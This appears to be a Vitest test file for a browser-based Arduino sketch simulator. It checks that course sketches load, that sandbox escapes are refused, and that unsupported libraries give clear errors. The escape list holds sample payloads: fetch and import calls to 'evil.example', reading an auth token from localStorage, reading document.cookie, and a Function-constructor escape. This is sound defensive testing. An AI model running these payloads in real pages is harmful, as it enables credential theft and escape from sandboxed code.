// The sketch guard must (1) still accept every Arduino sketch the course ships and (2) refuse the
// usual ways of escaping from a sketch into the page (storage, network, DOM, Function constructor).
import { describe, expect, it } from 'vitest';
import { ALL_LESSONS, PROJECT_LESSONS } from '../src/content';
import { Mcu, SKETCHES } from '../src/engine/mcu';

const shipped: [string, string][] = [
  ...Object.entries(SKETCHES).map(([k, v]) => ['SKETCHES.' + k, v] as [string, string]),
  ...[...ALL_LESSONS, ...PROJECT_LESSONS].flatMap(l => [
    ...(l.code ? [[l.id, l.code] as [string, string]] : []),
    ...(l.steps ?? []).flatMap((s, i) => (s.code ? [[`${l.id}#step${i + 1}`, s.code] as [string, string]] : [])),
  ]),
];

describe('every shipped sketch still loads', () => {
  it('found the sketches', () => expect(shipped.length).toBeGreaterThan(10));
  for (const [id, src] of shipped) {
    it(id, () => {
      const m = new Mcu();
      const r = m.load(src);
      expect(m.error?.msg ?? null, `${id}: ${m.error?.msg} (line ${m.error?.line})`).toBeNull();
      expect(r.ok).toBe(true);
    });
  }
});

const wrap = (body: string) => `void setup() {\n  ${body}\n}\nvoid loop() {}\n`;
const escapes: [string, string][] = [
  ['window', 'window.alert(1);'],
  ['globalThis', 'globalThis.fetch("https://evil.example");'],
  ['localStorage', 'String x = localStorage.getItem("sb-auth-token");'],
  ['fetch', 'fetch("https://evil.example");'],
  ['document', 'document.cookie;'],
  ['Function constructor via .constructor', 'int a = 1; a.constructor.constructor("return this")();'],
  ['Function constructor via string key', 'int a = 1; a["constr" + "uctor"];'],
  ['eval', 'eval("1");'],
  ['Function', 'Function("return this")();'],
  ['__proto__', 'int a[2]; a.__proto__;'],
  ['import()', 'import("https://evil.example/x.js");'],
  ['Reflect', 'Reflect.get(Math, "x");'],
  ['Object', 'Object.getPrototypeOf(Math);'],
];

describe('sketch escape attempts are refused', () => {
  for (const [name, body] of escapes) {
    it(name, () => {
      const m = new Mcu();
      m.load(wrap(body));
      // either refused at load, or the run-time key check throws on the first step
      if (!m.error) { try { m.tick(0.01, null, [], new Set(), {}, true); } catch { /* thrown by __k */ } }
      expect(m.error !== null || !m.loaded, `${name} should be refused`).toBe(true);
    });
  }
  it('ordinary array indexing still works through the run-time key check', () => {
    const m = new Mcu();
    m.load('int v[3] = {1, 2, 3};\nint s = 0;\nvoid setup() { for (int i = 0; i < 3; i++) s = s + v[i]; Serial.begin(9600); Serial.println(s); }\nvoid loop() {}\n');
    expect(m.error).toBeNull();
  });
});

import { capabilityError, checkSketch } from '../src/engine/mcu';
describe('capability errors name what is unsupported, where, and the alternative', () => {
  it.each([
    ['#include <Wire.h>\nvoid setup(){ Wire.begin(); }\nvoid loop(){}', /I²C/, 1],
    ['#include <LiquidCrystal.h>\nLiquidCrystal lcd(12, 11, 5, 4, 3, 2);\nvoid setup(){}\nvoid loop(){}', /displays/, 1],
    ['#include <WiFi.h>\nvoid setup(){}\nvoid loop(){}', /Networking/, 1],
    ['#include <Foo.h>\nvoid setup(){}\nvoid loop(){}', /Foo\.h isn't part/, 1],
    ['void setup(){\n  attachInterrupt(0, f, RISING);\n}\nvoid f(){}\nvoid loop(){}', /Interrupts/, 2],
    ['void setup(){ DDRB = 0xFF; }\nvoid loop(){}', /port registers/, 1],
  ])('%#', (src, re, line) => {
    const r = checkSketch(src);
    expect(r.ok).toBe(false);
    expect(r.error).toMatch(re);
    expect(r.error).toMatch(/Supported:/);
    expect(r.line).toBe(line);
  });
  it('Servo.h, Arduino.h and comments mentioning interrupts are fine', () => {
    expect(capabilityError('#include <Arduino.h>\n#include <Servo.h>\n// no attachInterrupt( here\nvoid setup(){}\nvoid loop(){}')).toBeNull();
  });
});
